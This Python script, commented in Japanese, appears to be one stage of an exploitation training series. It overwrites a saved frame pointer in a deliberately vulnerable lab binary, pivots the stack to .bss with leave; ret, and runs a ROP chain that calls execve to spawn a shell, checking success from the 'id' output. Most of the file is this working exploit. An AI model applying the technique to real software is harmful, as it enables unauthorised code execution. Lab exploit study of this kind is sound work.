"""exploit_pivot.py の段階。"""
from .common import *  # noqa: F401,F403

from . import marker as stage_marker
# -*- coding: utf-8 -*-
"""保存 rbp を壊して leave; ret で .bss にピボットする（x64 / qemu 越し）。aarch64 の Lv16 と対。

題材は `hello_pivot`（`-fno-stack-protector -no-pie -O0`）。`vuln()` は `buf[64]` に
72 バイトしか読まないので、**保存 RIP（buf+72）には届かない**。届くのは buf+64 の
保存 rbp だけ。そこで rbp に「2段目のチェーンを置いた `.bss` の stage」を入れる。

    vuln の leave      : rbp ← stage（偽の値）。rsp は vuln のフレームのまま
    middle の leave    : rsp ← rbp(= stage)。pop rbp で stage[0:8]、ret で stage[8:16]
    以降は stage 上の ROP チェーン

aarch64 版は `ldp` で x29/x30 を同時に復元するので outer() の `mov sp, x29` まで
待つ必要があったが、x86_64 は `leave; ret` がそのまま効くので middle で終わる。

1回目は `main` の `read(0, stage, 512)` が受ける（.bss に2段目を置く）。
2回目は `vuln` の `read(0, buf, 72)`。

判定はシェルの `id` 出力と `PIVOT_X64_OK`。`puts(buf)` がペイロードを echo するので、
echo では判定しない。
"""




BIN = "hello_pivot"


def main():
    elf = ELF(binary(BIN), checksec=False)
    g = lambda n: elf.symbols[n]
    stage = g("stage")

    if "argv_exec_pivot" not in elf.symbols:
        print("gadgets.S の Lv16 用シンボルが無い（make x64 をやり直す）")
        return 1

    chain = bytearray(512)
    chain[0:8] = p64(0)                                  # middle の leave が pop する rbp
    chain[8:16] = p64(g("gadget_pop_rdi"))
    chain[16:24] = p64(g("binsh_cmd"))
    chain[24:32] = p64(g("gadget_pop_rsi"))
    chain[32:40] = p64(g("argv_exec_pivot"))
    chain[40:48] = p64(g("gadget_pop_rdx"))
    chain[48:56] = p64(0)
    chain[56:64] = p64(g("gadget_pop_rax"))
    chain[64:72] = p64(59)                               # __NR_execve
    chain[72:80] = p64(g("gadget_syscall"))

    print(f"stage={stage:#x} vuln={g('vuln'):#x} middle={g('middle'):#x} "
          f"syscall={g('gadget_syscall'):#x}")

    io = spawn(BIN, no_aslr=False)
    io.send(bytes(chain))                    # 1) .bss に2段目
    io.send(b"A" * 64 + p64(stage))          # 2) 保存 rbp を stage に（保存 RIP は届かない）
    io.shutdown("send")
    out = io.recvall(timeout=6).decode(errors="replace")
    rc = io.poll()
    io.close()

    print(out.strip()[-300:])
    if "PIVOT_X64_OK" in out and "uid=" in out:
        print(stage_marker(16))
        return 0
    print(f"失敗: rc={rc}")
    return 1


def run() -> bool:
    """段階を実行して成否だけを返す（CLI が RESULT 行を出す）。

    旧スクリプトの `main()` は「成功なら return 0 / 失敗なら return 1」のもの、
    何も返さず print で終わるもの、`sys.exit(0/1)` で終わるものが混在しているので、
    3つとも同じ意味に畳む（None は成功、SystemExit はそのコード）。
    """
    try:
        rc = main()
    except SystemExit as e:
        rc = e.code if isinstance(e.code, int) else (0 if e.code is None else 1)
    if rc is None:            # 判定を返していない main は失敗扱い（以前は成功にしていた）
        log.failure("main() が成否を返していない（run() が判定できない）")
        return False
    if isinstance(rc, bool):  # True/False を返す段階（mprotect）
        return rc
    return rc == 0            # 0/1 を返す段階
